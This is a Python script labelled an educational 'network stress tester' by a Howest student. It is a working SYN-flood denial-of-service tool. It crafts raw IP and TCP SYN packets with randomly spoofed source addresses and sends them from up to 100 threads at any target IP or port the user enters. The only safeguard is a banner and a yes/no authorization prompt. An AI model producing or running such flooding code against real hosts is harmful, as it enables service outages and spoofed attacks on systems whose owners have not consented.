#!/usr/bin/env python3
import socket
import random
import time
from threading import Thread
import sys
import struct

def display_warning():
    BANNER = r"""
                     ________  ___  ___  ________  ___        ________  
                    |\   ____\|\  \|\  \|\  ___  \|\  \      |\_____  \ 
                    \ \  \___|\ \  \\\  \ \____   \ \  \      \|___/  /|
                     \ \_____  \ \   __  \|____|\  \ \  \         /  / /
                      \|____|\  \ \  \ \  \  __\_\  \ \  \____   /  / / 
                        ____\_\  \ \__\ \__\|\_______\ \_______\/__/ /  
                       |\_________\|__|\|__|\|_______|\|_______||__|/   
                       \|_________|"""
    HEADER = """
                    ****************************************************************
                    * NETWORK STRESS TESTER - EDUCATIONAL PURPOSES ONLY            *
                    * Made by Zeiniddin@Howest                                     *
                    ****************************************************************
                    """
    print(BANNER)
    print(HEADER)
    input("Press ENTER to continue if you have proper authorization...")

def resolve_target(target):
    """Resolve domain to IP address if needed"""
    try:
        # Check if input is already an IP address
        socket.inet_aton(target)
        return target
    except socket.error:
        try:
            # Resolve domain to IP
            ip = socket.gethostbyname(target)
            print(f"Resolved {target} to {ip}")
            return ip
        except socket.gaierror:
            print(f"Error: Could not resolve {target}")
            sys.exit(1)

def get_test_parameters():
    print("\n" + "=" * 50)
    print("NETWORK TEST PARAMETERS")
    print("=" * 50)

    target = input("Target IP or domain: ").strip()
    try:
        target_port = int(input("Target port (1-65535): ").strip())
        duration = int(input("Test duration (seconds): ").strip())
        thread_count = int(input("Thread count (1-100): ").strip())

        if not (1 <= target_port <= 65535):
            raise ValueError("Invalid port number")
        if duration <= 0:
            raise ValueError("Duration must be positive")
        if not (1 <= thread_count <= 100):
            raise ValueError("Thread count must be 1-100")

        # Resolve target (domain to IP if needed)
        target_ip = resolve_target(target)
        return target_ip, target_port, duration, thread_count

    except ValueError as e:
        print(f"Invalid input: {e}")
        sys.exit(1)

class NetworkStressTester:
    def __init__(self, target_ip, target_port):
        self.target_ip = target_ip
        self.target_port = target_port
        self.packet_count = 0
        self.running = False

    def _checksum(self, msg):
        """Calculate packet checksum"""
        s = 0
        for i in range(0, len(msg), 2):
            w = msg[i] + (msg[i + 1] << 8) if i + 1 < len(msg) else msg[i]
            s = s + w
        s = (s >> 16) + (s & 0xffff)
        s = ~s & 0xffff
        return s

    def _generate_syn_packet(self):
        """Generate a complete SYN packet with proper headers"""
        source_ip = socket.inet_ntoa(struct.pack('!I', random.randint(1, 0xffffffff)))
        dest_ip = self.target_ip
        source_port = random.randint(1024, 65535)

        # IP Header
        ip_ver_ihl = 0x45  # IPv4, 5 word header
        ip_tos = 0
        ip_tot_len = 0  # Kernel will fill
        ip_id = random.randint(0, 65535)
        ip_frag_off = 0
        ip_ttl = 64
        ip_proto = socket.IPPROTO_TCP
        ip_check = 0  # Kernel will fill
        ip_saddr = socket.inet_aton(source_ip)
        ip_daddr = socket.inet_aton(dest_ip)

        ip_header = struct.pack('!BBHHHBBH4s4s',
                                ip_ver_ihl,
                                ip_tos,
                                ip_tot_len,
                                ip_id,
                                ip_frag_off,
                                ip_ttl,
                                ip_proto,
                                ip_check,
                                ip_saddr,
                                ip_daddr)

        # TCP Header
        tcp_source = source_port
        tcp_dest = self.target_port
        tcp_seq = random.randint(0, 4294967295)
        tcp_ack_seq = 0
        tcp_doff = 5  # Data offset
        tcp_flags = 0x02  # SYN flag
        tcp_window = 5840
        tcp_check = 0
        tcp_urg_ptr = 0

        tcp_offset_res = (tcp_doff << 4) | 0
        tcp_header = struct.pack('!HHLLBBHHH',
                                 tcp_source,
                                 tcp_dest,
                                 tcp_seq,
                                 tcp_ack_seq,
                                 tcp_offset_res,
                                 tcp_flags,
                                 tcp_window,
                                 tcp_check,
                                 tcp_urg_ptr)

        # Pseudo header for checksum
        psh = struct.pack('!4s4sBBH',
                          ip_saddr,
                          ip_daddr,
                          0,
                          ip_proto,
                          len(tcp_header))
        psh = psh + tcp_header

        # Calculate checksum
        tcp_check = self._checksum(psh)
        tcp_header = struct.pack('!HHLLBBH',
                                 tcp_source,
                                 tcp_dest,
                                 tcp_seq,
                                 tcp_ack_seq,
                                 tcp_offset_res,
                                 tcp_flags,
                                 tcp_window) + struct.pack('H', tcp_check) + struct.pack('!H', tcp_urg_ptr)

        return ip_header + tcp_header

    def _send_packets(self):
        """Thread worker for sending test packets"""
        try:
            # Create raw socket (requires admin/root privileges)
            sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW)
            sock.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)

            while self.running:
                try:
                    packet = self._generate_syn_packet()
                    sock.sendto(packet, (self.target_ip, 0))  # Port 0 for raw socket
                    self.packet_count += 1
                    time.sleep(0.01)
                except Exception as e:
                    print(f"\nPacket send error: {e}")
                    break
        finally:
            sock.close()

    def run_test(self, duration, thread_count):
        """Run the network stress test"""
        if not self._verify_authorization():
            print("❌ Authorization check failed. Aborting.")
            return

        print(f"\nStarting TEST for {duration} seconds with {thread_count} threads...")
        self.running = True
        threads = []

        # Start worker threads
        for _ in range(thread_count):
            t = Thread(target=self._send_packets)
            t.daemon = True
            t.start()
            threads.append(t)

        # Run for specified duration
        start_time = time.time()
        while time.time() - start_time < duration:
            time.sleep(1)
            print(f"\rPackets sent: {self.packet_count}", end='', flush=True)

        self.running = False

        # Wait for threads to finish
        for t in threads:
            t.join()

        print(f"\n\nTest COMPLETE. Total packets sent: {self.packet_count}")
        print(f"Average rate: {self.packet_count / duration:.2f} packets/second")

    def _verify_authorization(self):
        """Verify the user has permission to test"""
        print("\n" + "=" * 50)
        print("AUTHORIZATION VERIFICATION")
        print("=" * 50)
        print(f"You are about to test: {self.target_ip}:{self.target_port}")
        print("\nYou MUST have:")
        print("- Written permission from network owner")
        print("- Legal authority to conduct testing")
        print("- Safeguards to prevent system damage")

        response = input("\nDo you have proper authorization? (yes/no): ").strip().lower()
        return response == 'yes'

def main():
    display_warning()

    try:
        target_ip, target_port, duration, thread_count = get_test_parameters()
        tester = NetworkStressTester(target_ip, target_port)
        tester.run_test(duration, thread_count)

    except KeyboardInterrupt:
        print("\nTest stopped by user")
    except Exception as e:
        print(f"Error: {e}")
    finally:
        print("\nSecurity testing complete. Review logs and report findings.")

if __name__ == "__main__":
    main()